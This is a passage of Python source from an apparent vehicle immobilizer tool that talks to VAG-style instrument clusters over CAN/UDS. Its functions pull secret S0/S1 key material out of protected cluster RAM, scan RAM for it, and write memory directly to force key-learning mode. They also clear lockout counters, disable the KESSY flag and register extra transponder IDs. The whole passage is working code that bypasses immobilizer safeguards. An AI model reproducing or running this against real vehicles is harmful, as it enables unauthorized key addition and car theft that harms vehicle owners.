        rem_keys=rem_keys,
    )
    if unavailable:
        msg += " " + tr("can.coil.unavailable", fields=", ".join(unavailable))
    if not list_complete:
        msg += " " + (
            tr("can.coil.key_ids_kl15_off")
            if key_ids_nrc22
            else tr("can.coil.incomplete_list")
        )
    if unavailable or not list_complete:
        reporter.warning(msg)
    else:
        reporter.info(msg)
    return {
        "ok": list_complete and not unavailable,
        "unavailable": unavailable,
        "key_list_complete": list_complete,
        "key_ids_kl15_off": key_ids_nrc22,
        "coil_id_read": r_02e4 is not None,
        "summary": msg,
        "coil_key_id": coil_key_id,
        "coil_key_raw_hex": coil_key_raw_hex,
        "learned_key_ids": learned_key_ids,
        "learned_keys": learned,
        "remaining_keys": rem_keys,
        "mode_family": mode_fam,
        "power_class": d_02ed["power_class"],
        "power_class_hex": d_02ed["power_class_hex"],
        "keyless_coded": d_02ed["keyless_coded"],
        "lockout_minutes": lock_mins,
        "challenge_r": st_02e0.hex().upper(),
        "slaves_02ee": d_02ee,
        "transponder_known": tp_known,
        "transponder_locked": tp_locked,
        "transponder_var_ok": tp_var_ok,
        "transponder_own_unlisted": tp_own_unlisted,
    }


def fpke_extract_live_s0_s1_from_coil(
    link: FpkeCanLink,
    *,
    expected_crc_a_le: bytes | str | None = None,
    expected_crc_b_le: bytes | str | None = None,
    frame_delay: float = FPKE_DEFAULT_FRAME_DELAY,
    wake_seconds: float = 4.0,
    poll_timeout: float = 4.0,
    reporter: OperationReporter = NULL_REPORTER,
) -> dict[str, Any]:
    """Extract live 32-byte `S0 || S1` (`Slot A / Slot B`) from cluster RAM when a working key is recognized by the coil.

    Checks SW 83A RAM (`0xFEDF2D44`, flag `0xFEDF2D79`, EEL 0x69 `0xFEDF1E2C`) and SW 1703 RAM (`0xFEDF5650`,
    flag `0xFEDF5685`, EEL 0x69 `0xFEDF4A58`), verifying `CRC-32(Slot A)` and `CRC-32(Slot B)` against `EEL 0x68`.
    """
    from contitool.core.fpke import fpke_verify_s0_s1

    link.start_keepalive()
    fpke_ensure_level8(link, frame_delay=frame_delay, wake_seconds=wake_seconds, reporter=reporter)

    # Trigger a quick coil read in 10 03 first so the LF reader is active, then switch back to 10 60 for 0x23
    coil_key_id: str | None = None
    with contextlib.suppress(Exception):
        link.request_uds(b"\x10\x03", 0x50, timeout=1.5)
        r_02e4 = link.request_uds(b"\x22\x02\xe4", 0x62, timeout=2.5)
        if len(r_02e4) >= 7 and r_02e4[3:7] not in (b"\x00" * 4, b"\xff" * 4):
            coil_key_id = r_02e4[3:7].hex().upper()
    link.request_uds(b"\x10\x60", 0x50, timeout=2.0)

    _, detected_r68_base, _ = _detect_fpke_nvm_ram_bases(link)
    active_prof = _resolve_link_profile(link)
    for p_dict in FPKE_PROFILES.values():
        if int(p_dict["ram_eel68_addr"]) == detected_r68_base:
            active_prof = p_dict
            break
    p_tag = str(active_prof["name"]).upper()
    s0_a = int(active_prof["ram_s0_addr"])
    e69_a = int(active_prof["ram_eel69_addr"])
    live_slot_candidates: tuple[tuple[str, int, int, int, int], ...] = (
        (
            f"SW {p_tag} Slot RAM (0x{s0_a:08X})",
            s0_a,
            int(active_prof["ram_slots_flag_addr"]),
            int(active_prof["ram_recog_state_addr"]),
            int(active_prof["ram_last_key_id_addr"]),
        ),
    )

    deadline = time.monotonic() + max(0.0, poll_timeout)
    last_recog_state: int | None = None
    last_slots_flag: int | None = None
    restored_kessy: tuple[int, int] | None = None
    attempt_idx = 0

    try:
        while True:
            reporter.check_cancelled()
            for src_label, s0_addr, flag_addr, recog_addr, id_addr in live_slot_candidates:
                with contextlib.suppress(Exception):
                    raw_32 = fpke_read_memory_0x23(link, s0_addr, 32)
                    if len(raw_32) != 32:
                        continue
                    s0, s1 = raw_32[:16], raw_32[16:32]
                    fl_val = fpke_read_memory_0x23(link, flag_addr, 1)[0]
                    last_slots_flag = fl_val
                    rc_val = fpke_read_memory_0x23(link, recog_addr, 1)[0]
                    last_recog_state = rc_val
                    if not coil_key_id:
                        raw_kid = fpke_read_memory_0x23(link, id_addr, 4)
                        if raw_kid not in (b"\x00" * 4, b"\xff" * 4):
                            coil_key_id = raw_kid[::-1].hex().upper()

                    ver = fpke_verify_s0_s1(s0, s1, expected_crc_a_le, expected_crc_b_le)
                    if ver["valid"] and (expected_crc_a_le is not None or fl_val == 0x03):
                        msg = tr(
                            "can.fpke.secret_s0_s1_extracted_src_label_verified",
                            src_label=src_label,
                            crc_a_le_hex=ver['crc_a_le_hex'],
                            crc_b_le_hex=ver['crc_b_le_hex'],
                        )
                        reporter.success(msg)
                        return {
                            "ok": True,
                            "summary": msg,
                            **ver,
                            "source": src_label,
                            "source_addr": f"0x{s0_addr:08X}",
                            "coil_key_id": coil_key_id,
                            "slots_flag": fl_val,
                            "recog_state": rc_val,
                        }

            # On a KESSY unit (0x5303 bit 7 = 0x80), temporarily enable the local LF coil in RAM while polling
            if attempt_idx == 0 and restored_kessy is None and poll_timeout >= 0.5 and time.monotonic() < deadline:
                _, r68_base, _ = _detect_fpke_nvm_ram_bases(link)
                with contextlib.suppress(Exception):
                    orig_5303 = fpke_read_memory_0x23(link, r68_base + 0x4B, 1)[0]
                    if orig_5303 not in (0xAA, 0xFF) and (orig_5303 & 0x80):
                        fpke_write_memory_0x3d(link, r68_base + 0x4B, bytes([orig_5303 & ~0x80]))
                        restored_kessy = (r68_base + 0x4B, orig_5303)
                        with contextlib.suppress(Exception):
                            link.request_uds(b"\x10\x03", 0x50, timeout=1.5)
                            r_02e4 = link.request_uds(b"\x22\x02\xe4", 0x62, timeout=2.5)
                            if len(r_02e4) >= 7 and r_02e4[3:7] not in (b"\x00" * 4, b"\xff" * 4):
                                coil_key_id = r_02e4[3:7].hex().upper()
                        link.request_uds(b"\x10\x60", 0x50, timeout=2.0)

            attempt_idx += 1
            if time.monotonic() >= deadline:
                break
            time.sleep(0.35)
    finally:
        if restored_kessy is not None:
            with contextlib.suppress(Exception):
                link.request_uds(b"\x10\x60", 0x50, timeout=1.5)
                fpke_write_memory_0x3d(link, restored_kessy[0], bytes([restored_kessy[1]]))

    # Fallback 1: EEL 0x0069 RAM mirror (checked only after live Slot RAM polling so stale synthetic S0/S1 never masks a real key)
    with contextlib.suppress(Exception):
        raw_69 = fpke_read_memory_0x23(link, e69_a, 32)
        if len(raw_69) == 32:
            ver_69 = fpke_verify_s0_s1(raw_69[:16], raw_69[16:32], expected_crc_a_le, expected_crc_b_le)
            eel69_present = False
            if expected_crc_a_le is None:
                with contextlib.suppress(Exception):
                    immo_flags = fpke_read_memory_0x23(link, detected_r68_base + 0x42, 1)[0]
                    eel69_present = immo_flags != 0xFF and bool(immo_flags & 0x01)
            if ver_69["valid"] and (expected_crc_a_le is not None or eel69_present):
                e69_label = f"SW {p_tag} EEL 0x69 RAM (0x{e69_a:08X})"
                msg = tr(
                    "can.fpke.secret_s0_s1_extracted_src_label_verified",
                    src_label=e69_label,
                    crc_a_le_hex=ver_69['crc_a_le_hex'],
                    crc_b_le_hex=ver_69['crc_b_le_hex'],
                )
                reporter.success(msg)
                return {
                    "ok": True,
                    "summary": msg,
                    **ver_69,
                    "source": e69_label,
                    "source_addr": f"0x{e69_a:08X}",
                    "coil_key_id": coil_key_id,
                    "slots_flag": last_slots_flag,
                    "recog_state": last_recog_state,
                }

    # Fallback: if expected CRC-32(A/B) are known, scan .secdata RAM (0xFEDF1D00..0xFEDF6400) in 256-byte pages
    if expected_crc_a_le and expected_crc_b_le:
        for page_addr in range(0xFEDF1D00, 0xFEDF6400, 0xE0):
            reporter.check_cancelled()
            with contextlib.suppress(Exception):
                chunk = fpke_read_memory_0x23(link, page_addr, 0x100)
                for off in range(0, len(chunk) - 32, 4):
                    s0, s1 = chunk[off : off + 16], chunk[off + 16 : off + 32]
                    ver = fpke_verify_s0_s1(s0, s1, expected_crc_a_le, expected_crc_b_le)
                    if ver["valid"]:
                        hit_addr = page_addr + off
                        src_label = f"RAM scan (0x{hit_addr:08X})"
                        msg = tr("can.fpke.secret_s0_s1_found_src_label_via", src_label=src_label)
                        reporter.success(msg)
                        return {
                            "ok": True,
                            "summary": msg,
                            **ver,
                            "source": src_label,
                            "source_addr": f"0x{hit_addr:08X}",
                            "coil_key_id": coil_key_id,
                            "slots_flag": last_slots_flag,
                            "recog_state": last_recog_state,
                        }

    diag_own_unlisted_id: str | None = None
    with contextlib.suppress(Exception):
        diag_poll = fpke_coil_poll_transponder(link, reporter=NULL_REPORTER)
        if diag_poll.get("transponder_own_unlisted") and diag_poll.get("coil_key_id"):
            diag_own_unlisted_id = str(diag_poll["coil_key_id"])
    if diag_own_unlisted_id:
        raise RuntimeError(
            tr(
                "can.fpke.slots_b_not_loaded_own_unlisted_key",
                coil_id=diag_own_unlisted_id,
                last_slots_flag=last_slots_flag,
                last_recog_state=last_recog_state,
            )
        )

    raise RuntimeError(
        tr(
            "can.fpke.slots_b_not_loaded_cluster_ram_yet",
            last_slots_flag=last_slots_flag,
            last_recog_state=last_recog_state,
        )
    )


def _detect_fpke_nvm_ram_bases(link: FpkeCanLink, kc_hex: str = "") -> tuple[int, int, int]:
    """Return `(r67_base, r68_base, r69_base)` in `.secdata` RAM for the active FPK_E firmware profile."""
    cur_key = getattr(link, "sw_profile", None)
    active_prof = _resolve_link_profile(link)
    active_bases = (
        int(active_prof["ram_eel67_addr"]),
        int(active_prof["ram_eel68_addr"]),
        int(active_prof["ram_eel69_addr"]),
    )
    cand_bases: list[tuple[int, int, int]] = []
    for p_name in ([cur_key] if cur_key in FPKE_PROFILES else []) + list(FPKE_PROFILES):
        p_dict = FPKE_PROFILES[str(p_name)]
        b_tup = (int(p_dict["ram_eel67_addr"]), int(p_dict["ram_eel68_addr"]), int(p_dict["ram_eel69_addr"]))
        if b_tup not in cand_bases:
            cand_bases.append(b_tup)

    kc_clean = "".join(kc_hex.split())
    if len(kc_clean) == 32:
        kc_bytes = bytes.fromhex(kc_clean)
        for b67, b68, b69 in cand_bases:
            with contextlib.suppress(Exception):
                if fpke_read_memory_0x23(link, b68 + 0x26, 16) == kc_bytes:
                    return b67, b68, b69
    if cur_key in FPKE_PROFILES and cur_key != "83a":
        return active_bases
    for b67, b68, b69 in cand_bases:
        with contextlib.suppress(Exception):
            mode_val = fpke_read_memory_0x23(link, b68 + 0x49, 1)[0]
            if mode_val <= 5:
                return b67, b68, b69
    return active_bases


def fpke_prepare_additive_coil_learning(
    link: FpkeCanLink,
    *,
    s0_hex: str,
    s1_hex: str,
    kc_hex: str = "",
    allowed_keys: int = 3,
    existing_key_display_ids: list[str] | None = None,
    expected_crc_a_le: bytes | str | None = None,
    expected_crc_b_le: bytes | str | None = None,
    frame_delay: float = FPKE_DEFAULT_FRAME_DELAY,
    wake_seconds: float = 4.0,
    reporter: OperationReporter = NULL_REPORTER,
) -> dict[str, Any]:
    """Method A (non-destructive): enter LF coil key-addition mode (`mode = 5`) via `UDS 0x3D` RAM setup without `2E 02F7`.

    Writes `S0 || S1` into the `EEL 0x69` RAM mirror (`0xFEDF1E2C` on SW 83A / `0xFEDF4A58` on SW 1703), sets bit 0
    of `immo_flags` (`0x52FA.0 = 1`), keeps all existing learned key IDs in `EEL 0x67` (`0xFEDF29E8` / `0xFEDF5306`),
    raises `allowed_keys` (e.g. `learned + 1`), clears `key_over_can` bit 7 (`0x5303.7 = 0` for local LF coil while
    remembering any KESSY flag for `80 00` restoration), and switches `immo_mode = 5` (`0x5301 = 5`) so internal
    transition `k = 7` stays in `mode = 5` even if `learned < allowed`.
    """
    from contitool.core.fpke import fpke_verify_s0_s1

    s0 = bytes.fromhex("".join(s0_hex.split()))
    s1 = bytes.fromhex("".join(s1_hex.split()))
    ver = fpke_verify_s0_s1(s0, s1, expected_crc_a_le, expected_crc_b_le)
    if not ver["valid"]:
        raise RuntimeError(
            tr(
                "can.fpke.s0_s1_verification_failed_crc_32_crc",
                crc_a_le_hex=ver['crc_a_le_hex'],
                expected_crc_a_le_hex=ver['expected_crc_a_le_hex'],
                crc_b_le_hex=ver['crc_b_le_hex'],
                expected_crc_b_le_hex=ver['expected_crc_b_le_hex'],
            )
        )

    if (
        getattr(link, "_active_coil_learn_mode", None) is not None
        or getattr(link, "_coil_progress", None) is not None
        or getattr(link, "_saved_coil_key_flags", None) is not None
    ):
        raise RuntimeError(tr("can.kombi.additive_already_active"))
    reporter.check_cancelled()
    link.start_keepalive()
    fpke_ensure_level8(link, frame_delay=frame_delay, wake_seconds=wake_seconds, reporter=reporter)

    # Read current live state via 02ED/02E5.. first
    pre_poll = fpke_coil_poll_transponder(link, reporter=reporter)
    cur_learned = int(pre_poll.get("learned_keys") or 0)
    target_allowed = max(cur_learned + 1, min(8, int(allowed_keys)))
    if target_allowed > 8:
        raise RuntimeError(tr("common.all_8_key_slots_already_full"))

    link.request_uds(b"\x10\x60", 0x50, timeout=2.0)

    r67_base, r68_base, r69_base = _detect_fpke_nvm_ram_bases(link, kc_hex)

    # Verify S0/S1 against live EEL 0x0068 CRC-32(Slot A/B) in RAM when present (or mandatory if caller passed no expected CRCs).
    live_crc_ab: bytes | None = None
    with contextlib.suppress(Exception):
        cand_crc_ab = fpke_read_memory_0x23(link, r68_base + 0x36, 8)
        if len(cand_crc_ab) == 8:
            live_crc_ab = cand_crc_ab
    if not ver["expected_crc_a_le_hex"] or not ver["expected_crc_b_le_hex"]:
        if live_crc_ab is None:
            raise RuntimeError(tr("can.coil.crc_missing"))
        for crc, computed in (
            (live_crc_ab[:4], ver["crc_a_le_hex"]),
            (live_crc_ab[4:8], ver["crc_b_le_hex"]),
        ):
            if crc in (b"\x00" * 4, b"\xff" * 4, b"\xaa" * 4) or crc.hex().upper() != computed:
                raise RuntimeError(tr("can.kombi.additive_crc_unconfirmed"))
    elif live_crc_ab is not None:
        for crc, computed in (
            (live_crc_ab[:4], ver["crc_a_le_hex"]),
            (live_crc_ab[4:8], ver["crc_b_le_hex"]),
        ):
            if crc not in (b"\x00" * 4, b"\xff" * 4, b"\xaa" * 4) and crc.hex().upper() != computed:
                raise RuntimeError(tr("can.kombi.additive_crc_unconfirmed"))

    # Read current EEL 0x67 RAM mirror (37 bytes) and preserve existing learned key IDs
    r67_raw = bytearray(fpke_read_memory_0x23(link, r67_base, 37))
    validate_additive_source(pre_poll, r67_raw, existing_key_display_ids)
    # Ensure free slots [cur_learned..7] are 0xFFFFFFFF so 0x13DFA6 treats new blank key as unlearned
    for slot in range(cur_learned, 8):
        r67_raw[slot * 4 : (slot + 1) * 4] = b"\xff\xff\xff\xff"
    r67_raw[0x20] = target_allowed
    r67_raw[0x21] = (r67_raw[0x21] & 0xF0) | (cur_learned & 0x0F)
    # Match firmware learning-open (`0x0013A544` k=1): reset UHF FFB queue counter (`+0x22`), clear failed
    # FFB slot mask (`+0x23`, B128B00), and arm Channel 3 FFB sync-pending flag (`+0x24 = 0x80`).
    r67_raw[0x22] = 0x00
    r67_raw[0x23] = 0x00
    r67_raw[0x24] = 0x80

    # Read current EEL 0x68 flags/mode/key_over_can bytes at +0x42..+0x4B (10 bytes)
    r68_tail = bytearray(fpke_read_memory_0x23(link, r68_base + 0x42, 10))
    kessy_saved = False
    if len(r68_tail) != 10 or not (
        (pre_poll.get("mode_family") == 2 and r68_tail[7] in (1, 2))
        or (pre_poll.get("mode_family") == 3 and r68_tail[7] == 5)
    ):
        raise RuntimeError(tr("can.kombi.additive_already_active"))
    reporter.check_cancelled()
    if r68_tail[0] in (0xAA, 0xFF):
        r68_tail[0] = 0x01
    else:
        r68_tail[0] |= 0x01  # 0x52FA bit 0 := 1 (S0/S1 present in 0x69)
    r68_tail[1:7] = b"\x00" * 6  # clear any lockout counters in RAM
    r68_tail[7] = 0x05           # 0x5301 := 5 (additive key learning mode 5; stays in 5 when learned < allowed)
    if r68_tail[8] in (0xAA, 0xFF):
        r68_tail[8] = 0x01
    orig_5303 = r68_tail[9]
    link._saved_coil_key_flags = (None, 0)
    if orig_5303 in (0xAA, 0xFF):
        r68_tail[9] = 0x00
    else:
        if orig_5303 & 0x80:
            link._saved_coil_key_flags = (r68_base + 0x4B, orig_5303)
            kessy_saved = True
        r68_tail[9] = orig_5303 & ~0x80  # 0x5303 bit 7 := 0 (local LF coil active during learning)

    try:
        # Write S0||S1 to EEL 0x69 RAM, updated EEL 0x67 RAM, and EEL 0x68 tail to RAM via 0x3D
        fpke_write_memory_0x3d(link, r69_base, s0 + s1)
        fpke_write_memory_0x3d(link, r67_base, bytes(r67_raw))
        if r67_base - r68_base == 0x4E:
            fpke_write_memory_0x3d(link, r67_base + 0x25, b"\x00" * 119)
        active_prof = _resolve_link_profile(link)
        for p_dict in FPKE_PROFILES.values():
            if int(p_dict["ram_eel68_addr"]) == r68_base:
                active_prof = p_dict
                break
        fpke_write_memory_0x3d(link, int(active_prof["ram_slots_flag_addr"]), b"\x00")
        fpke_write_memory_0x3d(link, r68_base + 0x42, bytes(r68_tail))
        poll = fpke_coil_poll_transponder(link, reporter=reporter)
        reporter.check_cancelled()
        confirm_additive(link, pre_poll, poll, target_allowed)
    except OperationCancelledError:
        link._coil_progress = None
        link._active_coil_learn_mode = None
        link._active_coil_kc = None
        raise
    except Exception as exc:
        link._coil_progress = None
        link._active_coil_learn_mode = None
        link._active_coil_kc = None
        raise RuntimeError(tr("can.kombi.additive_state_uncertain", stage="1A")) from exc
    link._active_coil_learn_mode = 5
    link._active_coil_kc = None
    kc_clean_add = "".join(kc_hex.split())
    if len(kc_clean_add) == 32:
        with contextlib.suppress(ValueError):
            link._active_coil_kc = bytes.fromhex(kc_clean_add)

    free_slots = max(0, target_allowed - cur_learned)
    msg = tr(
        "can.fpke.additive_learning_mode_mode_5_method_activated",
        cur_learned=cur_learned,
        free_slots=free_slots,
        target_allowed=target_allowed,
    )
    reporter.success(msg)
    return {
        "ok": True,
        "method": "additive_ram_mode5",
        "immo_mode": 5,
        "kessy_preserved": kessy_saved,
        "summary": msg,
        "preserved_keys": cur_learned,
        "allowed_keys": target_allowed,
        "r67_ram_addr": f"0x{r67_base:08X}",
        "r68_ram_addr": f"0x{r68_base:08X}",
        "r69_ram_addr": f"0x{r69_base:08X}",
        "poll": poll,
    }


def fpke_start_coil_key_learning(
    link: FpkeCanLink,
    *,
    vin: str,
    s0_hex: str,
    s1_hex: str,
    kc_hex: str,
    power_class: int,
    allowed_keys: int,
    partner_mask: int = 0x01,
    key_flags: int = 0x00,
    status_5302: int = 0x00,
    expected_crc_a_le: bytes | str | None = None,
    expected_crc_b_le: bytes | str | None = None,
    reporter: OperationReporter = NULL_REPORTER,
) -> dict[str, Any]:
    """Step 1 of LF coil key learning: validate `S0/S1` CRC-32 and send `2E 02F7` to enter `mode 2` (`allowed_keys = N, learned = 0`)."""
    from contitool.core.fpke import build_fpke_02f7_payload, fpke_verify_s0_s1

    s0 = bytes.fromhex("".join(s0_hex.split()))
    s1 = bytes.fromhex("".join(s1_hex.split()))
    kc = bytes.fromhex("".join(kc_hex.split()))
    ver = fpke_verify_s0_s1(s0, s1, expected_crc_a_le, expected_crc_b_le)
    if not ver["valid"]:
        raise RuntimeError(
            tr(
                "can.fpke.s0_s1_verification_failed_crc_32_crc_2",
                crc_a_le_hex=ver['crc_a_le_hex'],
                expected_crc_a_le_hex=ver['expected_crc_a_le_hex'],
                crc_b_le_hex=ver['crc_b_le_hex'],
                expected_crc_b_le_hex=ver['expected_crc_b_le_hex'],
            )
        )

    _enter_coil_session_1003(link, timeout=2.0)
    st_02ef = _read_coil_did(link, 0x02EF, 6)
    if st_02ef[0] > 0:
        raise RuntimeError(
            tr("can.fpke.class_0_02e3_02f7_lockout_timer_active", st_02ef=st_02ef[0])
        )

    # 6-partner V850E2 Kombi (`SW 2220 / 2210`, `eel66 <= 17` or `DID 0x02EE` < 10 payload bytes, `0x00175796`)
    # checks `P[0x42] <= 8` without `& 0x0F`; 8-partner V850E2 Kombi (`SW 0310 / 0312 / 4191`, `eel66 >= 22` and
    # 10-byte `DID 0x02EE`, `0x00194C50`) decodes `P[0x42]` bits 6..7 (`75 OCU` / `VTS`).
    eff_partner_mask = partner_mask & 0xFF
    if getattr(link, "ecu_kind", "") == "kombi" and (eff_partner_mask & 0xC0) != 0:
        has_8_partners = True
        with contextlib.suppress(Exception):
            from contitool.can.kombi import _get_link_kombi_profile

            k_prof = _get_link_kombi_profile(link)
            if int((k_prof.get("eel_ids") or {}).get(0x0066, 22)) <= 17:
                has_8_partners = False
        if has_8_partners:
            try:
                r_02ee_probe = link.request_uds(b"\x22\x02\xee", 0x62, timeout=2.0)
                if len(r_02ee_probe) < 13:
                    has_8_partners = False
            except Exception:
                has_8_partners = False
        if not has_8_partners:
            eff_partner_mask &= 0x3F
    req_02f7, _plain = build_fpke_02f7_payload(
        vin=vin,
        s0=s0,
        s1=s1,
        current_kc=kc,
        power_class=power_class,
        allowed_keys=allowed_keys,
        partner_mask=eff_partner_mask,
        key_flags=key_flags,
        status_5302=status_5302,
        force_local_coil=True,
    )
    reporter.info(
        tr("can.fpke.sending_adaptation_block_2e_02f7_87_b", allowed_keys=allowed_keys)
    )
    reporter.check_cancelled()
    link._coil_progress = None
    try:
        link.request_uds(req_02f7, 0x6E, timeout=8.0)
    except UdsNegativeResponse as exc_02f7:
        if (
            getattr(link, "ecu_kind", "") == "kombi"
            and (eff_partner_mask & 0xC0) != 0
            and exc_02f7.sid == 0x2E
            and exc_02f7.nrc == 0x31
        ):
            req_02f7_6p, _ = build_fpke_02f7_payload(
                vin=vin,
                s0=s0,
                s1=s1,
                current_kc=kc,
                power_class=power_class,
                allowed_keys=allowed_keys,
                partner_mask=eff_partner_mask & 0x3F,
                key_flags=key_flags,
                status_5302=status_5302,
                force_local_coil=True,
            )
            link.request_uds(req_02f7_6p, 0x6E, timeout=8.0)
        else:
            raise
    if key_flags & 0x80:
        link._saved_coil_key_flags = (None, key_flags & 0xFF)
    else:
        link._saved_coil_key_flags = None
    poll = fpke_coil_poll_transponder(link, reporter=reporter)
    link._coil_progress = confirm_open(poll, allowed_keys, first_registered=False)
    link._coil_attempt_uncertain = False
    link._active_coil_learn_mode = 2
    link._active_coil_kc = kc
    msg = tr(
        "can.fpke.learning_session_opened_2e_02f7_accepted_allowed",
        allowed_keys=allowed_keys,
        learned_keys=poll['learned_keys'],
    )
    reporter.success(msg)
    return {
        "ok": True,
        "summary": msg,
        "allowed_keys": allowed_keys,
        "poll": poll,
    }


class OwnLockedKeyMissingSyncError(RuntimeError):
    """The available buffers did not verify. This does not establish chip contents."""


def _poll_after_coil_rejection(
    link: FpkeCanLink, rejection: UdsNegativeResponse, reporter: OperationReporter
) -> dict[str, Any]:
    reporter.warning(tr("can.coil.nrc25_poll"))
    try:
        poll = fpke_coil_poll_transponder(link, reporter=reporter)
    except Exception as error:
        reporter.warning(tr("can.coil.unavailable", fields=type(error).__name__))
        raise RuntimeError(tr("can.coil.nrc25_unconfirmed")) from rejection
    if not poll["ok"]:
        raise RuntimeError(tr("can.coil.nrc25_unconfirmed")) from rejection
    return poll


def _fpke_probe_own_locked_key_missing_sync(
    link: FpkeCanLink,
    *,
    kc_hex: str = "",
    reporter: OperationReporter = NULL_REPORTER,
) -> bool:
    """Return `True` if RH850 `FPK_E` `Job 7` (`1A`/`1B`) rejected an own-locked key (`02EE == 0xBC`) with missing/invalid `Slot A/B`."""
    from contitool.core.fpke import fpke_verify_s0_s1

    has_l8 = bool(getattr(link, "level8_active", False))
    if not has_l8:
        with contextlib.suppress(Exception):
            has_l8 = fpke_check_level8(link) is not None
    if not has_l8 and (not getattr(link, "via_gateway", False) or getattr(link, "gateway_burst", None) is not None):
        with contextlib.suppress(Exception):
            fpke_ensure_level8(link, wake_seconds=1.2, reporter=reporter)
            has_l8 = bool(link.level8_active or fpke_check_level8(link) is not None)
    if not has_l8:
        return False
    with contextlib.suppress(Exception):
        link.request_uds(b"\x10\x60", 0x50, timeout=2.0)
        try:
            eff_kc_hex = kc_hex
            if not eff_kc_hex:
                saved_kc = getattr(link, "_active_coil_kc", None)
                if isinstance(saved_kc, (bytes, bytearray)) and len(saved_kc) == 16:
                    eff_kc_hex = bytes(saved_kc).hex()
            _, r68_base, _ = _detect_fpke_nvm_ram_bases(link, eff_kc_hex)
            active_prof = _resolve_link_profile(link)
            for p_dict in FPKE_PROFILES.values():
                if int(p_dict["ram_eel68_addr"]) == r68_base:
                    active_prof = p_dict
                    break
            slots_flag = fpke_read_memory_0x23(link, int(active_prof["ram_slots_flag_addr"]), 1)[0]
            if (slots_flag & 0x03) != 0x03:
                return False  # No fresh pair of buffers was confirmed.
            raw_crc_ab = fpke_read_memory_0x23(link, r68_base + 0x36, 8)
            raw_s0_s1 = fpke_read_memory_0x23(link, int(active_prof["ram_s0_addr"]), 32)
            exp_crc_a, exp_crc_b = raw_crc_ab[:4], raw_crc_ab[4:8]
            if (
                len(raw_s0_s1) != 32
                or exp_crc_a in (b"\x00" * 4, b"\xff" * 4, b"\xaa" * 4)
                or exp_crc_b in (b"\x00" * 4, b"\xff" * 4, b"\xaa" * 4)
            ):
                return False
            ver_s0 = fpke_verify_s0_s1(raw_s0_s1[:16], raw_s0_s1[16:32], exp_crc_a, exp_crc_b)
            return not ver_s0["valid"]
        finally:
            with contextlib.suppress(Exception):
                link.request_uds(b"\x10\x03", 0x50, timeout=2.0)
    return False


def _register_own_locked_0x9911_key_in_eel67(
    link: FpkeCanLink,
    coil_id: str,
    *,
    kc_hex: str = "",
    sl7_key: bytes | str | None = None,
    expected_fd11_id: str | None = None,
    tp_var_ok: bool = True,
    reporter: OperationReporter = NULL_REPORTER,
) -> bool:
    """Register a cryptographically verified own-locked key in `EEL 0x0067` during `Mode 3` when `Job 8` fails.

    Genuine VAG factory keys (`0xBB11` / `0x8811`) pass `Mode 3` (`Job 6` + `Job 8`) natively over `2E 02E1` when UHF
    capture succeeds, whereas `0x9911` transponders or KESSY bench setups without UHF/KESSY feedback complete `Job 6`
    (decrypting `Slot A/B` into RAM) and then abort `Job 8` with `7F 2E 25` — after which immediate `DID 0x02EE` polls
    may report either `0xBC` (`tp_var_ok=True`) or `0x3C` (`tp_var_ok=False`, #435). We always verify live decrypted
    `Slot A/B` `CRC-32` against `EEL 0x0068` before registering the UID in `EEL 0x0067`, rejecting both foreign keys
    and `CS`-only pre-locked transponders that would trigger `SAFE` on `KL.15`.
    """
    clean_id = "".join(coil_id.split()).upper()
    if len(clean_id) != 8 or clean_id in ("00000000", "FFFFFFFF"):
        return False
    if getattr(link, "ecu_kind", "") == "kombi":
        from contitool.can.kombi import _kombi_register_own_locked_0x9911_key_in_eel67

        return _kombi_register_own_locked_0x9911_key_in_eel67(
            link,
            clean_id,
            sl7_key=sl7_key,
            expected_fd11_id=expected_fd11_id,
            tp_var_ok=tp_var_ok,
            reporter=reporter,
        )

    has_l8 = bool(getattr(link, "level8_active", False))
    if not has_l8:
        with contextlib.suppress(Exception):
            has_l8 = fpke_check_level8(link) is not None
    if not has_l8 and (not getattr(link, "via_gateway", False) or getattr(link, "gateway_burst", None) is not None):
        with contextlib.suppress(Exception):
            fpke_ensure_level8(link, wake_seconds=1.5, reporter=reporter)
            has_l8 = bool(link.level8_active or fpke_check_level8(link) is not None)
    if not has_l8:
        return False

    key_le = bytes.fromhex(clean_id)[::-1]
    try:
        link.request_uds(b"\x10\x60", 0x50, timeout=2.0)
        try:
            eff_kc_hex = kc_hex
            if not eff_kc_hex:
                saved_kc = getattr(link, "_active_coil_kc", None)
                if isinstance(saved_kc, (bytes, bytearray)) and len(saved_kc) == 16:
                    eff_kc_hex = bytes(saved_kc).hex()
            r67_base, r68_base, _ = _detect_fpke_nvm_ram_bases(link, eff_kc_hex)
            active_prof = _resolve_link_profile(link)
            for p_dict in FPKE_PROFILES.values():
                if int(p_dict["ram_eel68_addr"]) == r68_base:
                    active_prof = p_dict
                    break
            flag_addr = int(active_prof["ram_slots_flag_addr"])
            s0_addr = int(active_prof["ram_s0_addr"])
            slots_flag = fpke_read_memory_0x23(link, flag_addr, 1)[0]
            if (slots_flag & 0x03) != 0x03:
                if tp_var_ok:
                    raise OwnLockedKeyMissingSyncError(
                        tr("can.fpke.key_learning_lf_coil_rejected_nrc_0x25_cs_only_no_sync", coil_id=clean_id)
                    )
                return False
            if not tp_var_ok:
                id_addr = active_prof.get("ram_last_key_id_addr")
                if id_addr:
                    with contextlib.suppress(Exception):
                        raw_last_kid = fpke_read_memory_0x23(link, int(id_addr), 4)
                        if (
                            len(raw_last_kid) == 4
                            and raw_last_kid not in (b"\x00" * 4, b"\xff" * 4)
                            and raw_last_kid != key_le
                        ):
                            return False
            raw_crc_ab = fpke_read_memory_0x23(link, r68_base + 0x36, 8)
            raw_s0_s1 = fpke_read_memory_0x23(link, s0_addr, 32)
            exp_crc_a, exp_crc_b = raw_crc_ab[:4], raw_crc_ab[4:8]
            if (
                len(raw_s0_s1) != 32
                or exp_crc_a in (b"\x00" * 4, b"\xff" * 4, b"\xaa" * 4)
                or exp_crc_b in (b"\x00" * 4, b"\xff" * 4, b"\xaa" * 4)
            ):
                return False
            if raw_s0_s1 in (b"\x00" * 32, b"\xff" * 32, b"\xaa" * 32):
                if tp_var_ok:
                    raise OwnLockedKeyMissingSyncError(
                        tr("can.fpke.key_learning_lf_coil_rejected_nrc_0x25_cs_only_no_sync", coil_id=clean_id)
                    )
                return False
            ver_s0 = fpke_verify_s0_s1(raw_s0_s1[:16], raw_s0_s1[16:32], exp_crc_a, exp_crc_b)
            if not ver_s0["valid"]:
                raise OwnLockedKeyMissingSyncError(
                    tr("can.fpke.key_learning_lf_coil_rejected_nrc_0x25_cs_only_no_sync", coil_id=clean_id)
                )
            r67_raw = bytearray(fpke_read_memory_0x23(link, r67_base, 37))
